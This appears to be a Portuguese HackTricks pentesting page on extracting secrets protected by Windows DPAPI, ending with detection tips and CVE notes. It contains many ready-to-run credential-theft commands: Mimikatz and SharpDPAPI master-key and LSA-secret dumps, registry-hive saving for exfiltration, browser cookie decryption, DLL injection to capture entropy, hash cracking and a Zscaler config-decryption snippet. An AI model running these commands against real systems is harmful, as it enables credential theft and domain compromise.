# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Extração de senhas

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>O que é DPAPI

A API de Proteção de Dados (DPAPI) é usada principalmente no sistema operacional Windows para a **criptografia simétrica de chaves privadas assimétricas**, utilizando segredos do usuário ou do sistema como uma fonte significativa de entropia. Essa abordagem simplifica a criptografia para os desenvolvedores, permitindo que criptografem dados com uma chave derivada dos segredos de logon do usuário ou, no caso da criptografia do sistema, dos segredos de autenticação de domínio do sistema, eliminando assim a necessidade de os desenvolvedores gerenciarem a proteção da própria chave de criptografia.

A maneira mais comum de usar a DPAPI é por meio das funções **`CryptProtectData` e `CryptUnprotectData`** , que permitem que os aplicativos criptografem e descriptografem dados usando o contexto de segurança do processo conectado no momento. Por padrão, os dados só podem ser descriptografados pelo mesmo usuário ou contexto do sistema que os criptografou.<sup>[[2]](#references)[[3]](#references)</sup>

Essas funções também aceitam um **parâmetro de entropia** opcional usado durante a criptografia e a descriptografia. Os dados protegidos com entropia opcional exigem o mesmo valor de entropia para serem descriptografados.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Geração de chaves de usuário

A DPAPI deriva um valor específico do usuário (geralmente chamado de **pré-chave**) das credenciais do usuário. A derivação exata depende da conta e da versão do sistema operacional. Por exemplo, o Impacket tenta um método HMAC-SHA1 baseado no resumo SHA-1 da senha em UTF-16LE, outro baseado no hash MD4/NT da senha e um método derivado de PBKDF2-SHA256 para usuários protegidos. Por isso, ferramentas offline muitas vezes conseguem derivar o material necessário tanto da senha em texto simples quanto de um hash NT disponível.<sup>[[2]](#references)[[10]](#references)</sup>

Isso é especialmente interessante porque, se um invasor conseguir obter o hash da senha do usuário, poderá:

- **Descriptografar todos os dados criptografados com DPAPI** usando a chave desse usuário, sem precisar entrar em contato com nenhuma API
- Tentar **quebrar a senha** offline para gerar a chave DPAPI válida

A DPAPI mantém uma ou mais **chaves mestras** para cada usuário, em vez de criar uma nova chave mestra para cada blob protegido. Cada chave mestra tem um **GUID** (identificador global exclusivo), e um blob criptografado registra qual chave mestra o protege.<sup>[[2]](#references)</sup>

Os arquivos de chave mestra são armazenados no diretório **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , onde `{SID}` é o Identificador de Segurança do usuário. O arquivo da chave mestra contém material protegido pela **pré-chave** do usuário e, para usuários de domínio, material de recuperação protegido por uma **chave de backup do domínio**.<sup>[[2]](#references)</sup>

Observe que a **chave de domínio usada para criptografar a chave mestra está nos controladores de domínio e nunca muda**; portanto, se um invasor tiver acesso ao controlador de domínio, poderá recuperar a chave de backup do domínio e descriptografar as chaves mestras de todos os usuários do domínio.<sup>[[2]](#references)</sup>

Os blobs criptografados contêm, em seus cabeçalhos, o **GUID da chave mestra** usada para criptografar os dados.

> [!TIP]
> Os blobs criptografados pela DPAPI começam com **`01 00 00 00`**

Localizar chaves mestras:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

É assim que se parece um conjunto de chaves mestras de um usuário:

![O que é DPAPI – geração de chaves de usuário: este é o aspecto de um conjunto de chaves mestras de um usuário](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Geração de chaves de máquina/sistema

Esta é a chave usada pela máquina para criptografar dados. Ela se baseia no **segredo LSA DPAPI_SYSTEM**, que é uma chave especial que somente o usuário SYSTEM pode acessar. Esta chave é usada para criptografar dados que precisam estar acessíveis ao próprio sistema, como credenciais no nível da máquina ou segredos de todo o sistema.<sup>[[2]](#references)</sup>

Observe que estas chaves **não têm um backup de domínio** , portanto só podem ser acessadas localmente:

- O **Mimikatz** pode acessá-lo despejando os segredos LSA com o comando: `mimikatz lsadump::secrets`
- O segredo é armazenado no Registro, então um administrador pode **modificar as permissões DACL para acessá-lo**. O caminho no Registro é: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Também é possível extrair os dados offline dos hives do Registro. Por exemplo, como administrador no destino, salve os hives e exfiltre-os:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Em seguida, na sua máquina de análise, recupere o segredo LSA DPAPI_SYSTEM dos hives e use-o para descriptografar blobs de DPAPI no escopo da máquina (por exemplo, credenciais de aplicativos protegidas pela máquina ou perfis de Wi-Fi):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Exemplo de DPAPI específico do Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Dados protegidos pelo DPAPI

Entre os dados pessoais protegidos pelo DPAPI estão:

- Credenciais do Windows
- Senhas e dados de preenchimento automático do Internet Explorer e do Google Chrome
- Senhas de contas de e-mail e FTP interno para aplicativos como Outlook e Windows Mail
- Senhas de pastas compartilhadas, recursos, redes sem fio e do Windows Vault, incluindo chaves de criptografia
- Senhas de conexões de área de trabalho remota, do .NET Passport e chaves privadas para diversos fins de criptografia e autenticação
- Senhas de rede gerenciadas pelo Gerenciador de Credenciais e dados pessoais em aplicativos que usam CryptProtectData, como Skype, MSN Messenger e outros
- Blobs criptografados no Registro
- ...

Os dados protegidos pelo sistema incluem:
- Senhas de Wi-Fi
- ...

As senhas de tarefas agendadas são uma questão separada de segredos LSA. Uma tarefa registrada com o [tipo de logon por senha](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) pode armazenar uma senha para recuperação de administrador local/SYSTEM; uma tarefa S4U ou com token interativo não comprova que uma senha foi salva. O principal da tarefa e o tipo de logon são indicadores mais confiáveis do que apenas o nome de execução.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Opções de extração da chave mestra

- Se o usuário tiver privilégios de administrador do domínio, poderá acessar a **chave de backup do domínio** para descriptografar todas as chaves mestras dos usuários no domínio:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Com privilégios de administrador local, é possível **acessar a memória do LSASS** para extrair as chaves mestras DPAPI de todos os usuários conectados e a chave SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Se o usuário tiver privilégios de administrador local, poderá acessar o **segredo LSA DPAPI_SYSTEM** para descriptografar as chaves mestras da máquina:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Se a senha ou o hash NTLM do usuário forem conhecidos, você poderá **descriptografar diretamente as chaves mestras do usuário**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Se você estiver em uma sessão como o usuário, é possível solicitar ao DC a **chave de backup para descriptografar as chaves mestras usando RPC**. Se você for administrador local e o usuário estiver conectado, poderá **roubar o token da sessão dele** para isso:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Listar o Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Acessar dados criptografados com DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Localizar dados criptografados com DPAPI

Os **arquivos protegidos** comuns dos usuários estão em:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Verifique também substituindo `\Roaming\` por `\Local\` nos caminhos acima.

Exemplos de enumeração:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) pode localizar blobs criptografados com DPAPI no sistema de arquivos, no registro e em blobs B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Observe que [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (do mesmo repositório) pode ser usado para descriptografar dados confidenciais protegidos com DPAPI, como cookies.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Receitas rápidas para Chromium/Edge/Electron (SharpChrome)

- Usuário atual: descriptografia interativa de logins/cookies salvos (funciona até mesmo com cookies vinculados ao aplicativo no Chrome 127+, pois a chave adicional é obtida do Gerenciador de Credenciais do usuário quando executado no contexto dele):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Análise offline quando você tem apenas os arquivos. Primeiro, extraia a chave de estado AES do "Local State" do perfil e, em seguida, use-a para descriptografar o banco de dados de cookies:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Triagem em todo o domínio/remota quando você tem a chave de backup DPAPI do domínio (PVK) e privilégios de administrador no host de destino:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Se você tiver a pré-chave/chave de credencial DPAPI de um usuário (obtida do LSASS), poderá ignorar a quebra da senha e descriptografar diretamente os dados do perfil:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Observações
- Versões mais recentes do Chrome/Edge podem armazenar determinados cookies usando criptografia "App-Bound". Não é possível descriptografar esses cookies específicos offline sem a chave adicional vinculada ao aplicativo; execute o SharpChrome no contexto do usuário de destino para obtê-la automaticamente. Consulte a publicação do blog de segurança do Chrome mencionada abaixo.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Acessar chaves e dados

- **Use o SharpDPAPI** para obter credenciais de arquivos criptografados com DPAPI da sessão atual:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Obtenha informações das credenciais** , como os dados criptografados e o guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Acesse as chaves mestras**:

Descriptografe uma chave mestra de um usuário solicitando a **chave de backup do domínio** usando RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

A ferramenta **SharpDPAPI** também oferece suporte a estes argumentos para descriptografia de chaves mestras (observe que é possível usar `/rpc` para obter a chave de backup do domínio, `/password` para usar uma senha em texto simples ou `/pvk` para especificar um arquivo de chave privada de domínio DPAPI...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Descriptografe dados usando uma chave mestra**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

A ferramenta **SharpDPAPI** também oferece suporte a estes argumentos para a descriptografia de `credentials|vaults|rdg|keepass|triage|blob|ps` (observe que é possível usar `/rpc` para obter a chave de backup do domínio, `/password` para usar uma senha em texto simples, `/pvk` para especificar um arquivo de chave privada de domínio DPAPI, `/unprotect` para usar a sessão do usuário atual...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Usar diretamente uma pré-chave/chave de credencial DPAPI (não é necessária senha)

Se você conseguir despejar o LSASS, o Mimikatz geralmente expõe uma chave DPAPI por logon que pode ser usada para descriptografar as chaves mestras do usuário sem conhecer a senha em texto simples. Passe esse valor diretamente para a ferramenta:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Descriptografe alguns dados usando a **sessão do usuário atual**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Descriptografia offline com Impacket dpapi.py

Se você tiver o SID e a senha (ou o hash NT) do usuário vítima, poderá descriptografar chaves mestras DPAPI e blobs do Credential Manager totalmente offline usando o dpapi.py do Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Identifique artefatos no disco:
  - Blob(s) do Credential Manager: %APPDATA%\Microsoft\Credentials\<hex>
  - Chave mestra correspondente: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Se as ferramentas de transferência de arquivos não forem confiáveis, codifique os arquivos em base64 no host e copie a saída:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Descriptografe a chave mestra com o SID e a senha/hash do usuário:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Use a chave mestra descriptografada para descriptografar o blob de credenciais:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Esse fluxo de trabalho costuma recuperar credenciais de domínio salvas por aplicativos que usam o Windows Credential Manager, incluindo contas administrativas (por exemplo, `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Como lidar com entropia opcional ("entropia de terceiros")

Alguns aplicativos passam um valor adicional de **entropia** para `CryptProtectData`. Sem esse valor, não é possível descriptografar o blob, mesmo que a chave mestra correta seja conhecida. Portanto, obter a entropia é essencial ao visar credenciais protegidas dessa forma (por exemplo, no Microsoft Outlook e em alguns clientes VPN).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) é uma DLL em modo de usuário que intercepta as funções DPAPI dentro do processo de destino e registra de forma transparente qualquer entropia opcional fornecida. Executar o EntropyCapture no modo de **injeção de DLL** em processos como `outlook.exe` ou `vpnclient.exe` gera um arquivo que associa cada buffer de entropia ao processo chamador e ao blob. A entropia capturada pode ser fornecida posteriormente ao **SharpDPAPI** (`/entropy:`) ou ao **Mimikatz** (`/entropy:<file>`) para descriptografar os dados.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Quebra offline de masterkeys (Hashcat e DPAPISnoop)

A Microsoft introduziu um formato de masterkey **contexto 3** a partir do Windows 10 v1607 (2016). O `hashcat` v6.2.6 (dezembro de 2023) adicionou os modos de hash **22100** (masterkey DPAPI v1, contexto ), **22101** (contexto 1) e **22102** (contexto 3), permitindo a quebra de senhas de usuário com aceleração por GPU diretamente do arquivo masterkey. Assim, os invasores podem realizar ataques com listas de palavras ou de força bruta sem interagir com o sistema-alvo.<sup>[[7]](#references)</sup>

O `DPAPISnoop` (2024) automatiza o processo:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

A ferramenta também pode analisar blobs de Credenciais e do Vault, descriptografá-los com chaves quebradas e exportar senhas em texto simples.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Acessar dados de outras máquinas

No **SharpDPAPI e SharpChrome** , você pode indicar a opção **`/server:HOST`** para acessar os dados de uma máquina remota. Naturalmente, você precisa conseguir acessar essa máquina e, no exemplo a seguir, presume-se que a **chave de backup de criptografia do domínio é conhecida**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Conexão com o banco de dados do servidor de relatórios do SSRS

Em um host do SQL Server Reporting Services (SSRS), o arquivo `RSReportServer.config` pode conter um `<Dsn>` criptografado para o banco de dados do servidor de relatórios.<sup>[[15]](#references)</sup> O SSRS protege essas configurações de conexão com uma **chave local no nível da máquina**; as credenciais de fontes de dados externas de relatórios, por sua vez, são criptografadas no banco de dados do servidor de relatórios com sua chave simétrica.<sup>[[14]](#references)</sup>

No caso relatado, o invasor extraiu o `Dsn` e tentou descriptografar seus bytes decodificados em Base64 usando `ProtectedData.Unprotect` e o escopo `LocalMachine`.<sup>[[13]](#references)</sup>

Com acesso de leitura ao arquivo de configuração do SSRS na máquina que o protegeu, localize o caminho real da instância e examine o valor. O caminho de exemplo é do SSRS 2017 e versões posteriores; a proteção no nível da máquina não exige o contexto da conta de serviço do SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Um `Dsn` vazio ou ausente não fornece nada para esse método descriptografar.<sup>[[15]](#references)</sup> Uma cadeia de conexão descriptografada **não** contém necessariamente uma senha reutilizável: o SSRS pode usar sua conta de serviço, ou uma conta de domínio configurada pode ter configurações separadas de `LogonUser`, `LogonDomain` e `LogonCred`.<sup>[[15]](#references)</sup> Copiar apenas o valor criptografado para outra máquina não fornece a essa máquina a chave de proteção do host de origem.<sup>[[14]](#references)</sup>

Para conhecer outros métodos de acesso ao SQL Server, consulte [Teste de intrusão no MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Outras ferramentas

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) é uma ferramenta que automatiza a extração de todos os usuários e computadores do diretório LDAP e a extração da chave de backup do controlador de domínio por RPC. Em seguida, o script resolve o endereço IP de todos os computadores e executa o smbclient em cada um deles para recuperar todos os blobs DPAPI de todos os usuários e descriptografar tudo com a chave de backup do domínio.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Com a lista de computadores extraída do LDAP, você pode encontrar todas as sub-redes, mesmo que não as conhecesse !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) pode despejar automaticamente segredos protegidos pelo DPAPI. A versão 2.x introduziu:<sup>[[9]](#references)</sup>

* Coleta paralela de blobs de centenas de hosts
* Análise de masterkeys de **contexto 3** e integração automática com o cracking do Hashcat
* Suporte a cookies criptografados do Chrome com “App-Bound” (consulte a próxima seção)
* Um novo modo **`--snapshot`** para consultar endpoints repetidamente e comparar os blobs recém-criados 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) é um analisador em C# de arquivos de masterkey/credenciais/cofre, que pode gerar formatos do Hashcat/JtR e, opcionalmente, iniciar o cracking automaticamente. Oferece suporte completo aos formatos de masterkey de máquina e usuário até o Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Detecções comuns

- Acesso a arquivos em `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` e outros diretórios relacionados ao DPAPI.
    - Especialmente por meio de um compartilhamento de rede, como **C$** ou **ADMIN$**.
- Uso de **Mimikatz**, **SharpDPAPI** ou ferramentas semelhantes para acessar a memória do LSASS ou despejar masterkeys.
- Evento **4662**: *Uma operação foi realizada em um objeto* – pode ser correlacionado ao acesso ao objeto **`BCKUPKEY`** .
- Evento **4673/4674** quando um processo solicita *SeTrustedCredManAccessPrivilege* (Gerenciador de Credenciais)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Vulnerabilidades e mudanças no ecossistema de 2023 a 2025

* **CVE-2023-36004 – Falsificação do canal seguro do Windows DPAPI** (novembro de 2023). Um invasor com acesso à rede poderia induzir um membro do domínio a obter uma chave de backup maliciosa do DPAPI, permitindo a descriptografia das masterkeys dos usuários. Corrigido na atualização cumulativa de novembro de 2023 – os administradores devem garantir que os controladores de domínio e as estações de trabalho estejam totalmente atualizados.<sup>[[4]](#references)</sup>
* A criptografia de cookies “App-Bound” do **Chrome 127** (julho de 2024) substituiu a proteção legada, baseada apenas no DPAPI, por uma chave adicional armazenada no **Gerenciador de Credenciais** do usuário. A descriptografia offline de cookies agora requer tanto a masterkey do DPAPI quanto a **chave vinculada ao aplicativo encapsulada em GCM**. SharpChrome v2.3 e DonPAPI 2.x conseguem recuperar a chave adicional quando executados no contexto do usuário.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Estudo de caso: Zscaler Client Connector – entropia personalizada derivada do SID

O Zscaler Client Connector armazena vários arquivos de configuração em `C:\ProgramData\Zscaler` (por exemplo, `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Cada arquivo é criptografado com **DPAPI (escopo de máquina)** , mas o fornecedor fornece **entropia personalizada** , que é *calculada em tempo de execução* , em vez de ser armazenada no disco.<sup>[[1]](#references)</sup>

A entropia é reconstruída a partir de dois elementos:

1. Um segredo codificado diretamente em `ZSACredentialProvider.dll`.
2. O **SID** da conta do Windows à qual a configuração pertence.

O algoritmo implementado pela DLL é equivalente a:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Como o segredo está incorporado em uma DLL que pode ser lida do disco, **qualquer invasor local com privilégios SYSTEM pode regenerar a entropia de qualquer SID** e descriptografar os blobs offline:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

A descriptografia revela a configuração JSON completa, incluindo cada **verificação da postura do dispositivo** e seu valor esperado – informações muito valiosas ao tentar contornar as verificações no lado do cliente.

> DICA: os outros artefatos criptografados (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) são protegidos com DPAPI **sem** entropia (`16` bytes zero). Portanto, eles podem ser descriptografados diretamente com `ProtectedData.Unprotect` assim que os privilégios SYSTEM forem obtidos.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Synacktiv – Você deve confiar na sua confiança zero? Contornando as verificações de postura do Zscaler](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [Segredos DPAPI. Análise de segurança e recuperação de dados no DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Lendo segredos criptografados com DPAPI usando Mimikatz e C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Vulnerabilidade de falsificação do Windows DPAPI (Data Protection Application Programming Interface)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Melhorando a segurança dos cookies do Chrome no Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: extração simples de entropia opcional do DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Notas de lançamento do hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – repositório do GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – página do projeto no PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: abuso de ACL do AD, quebra do Argon2 do KeePassXC e descriptografia do DPAPI para obter acesso de administrador ao DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – uso e opções](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI à solta: o uso de IA em ataques reais contra organizações](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Armazenar dados criptografados do servidor de relatórios](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - Arquivo de configuração RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
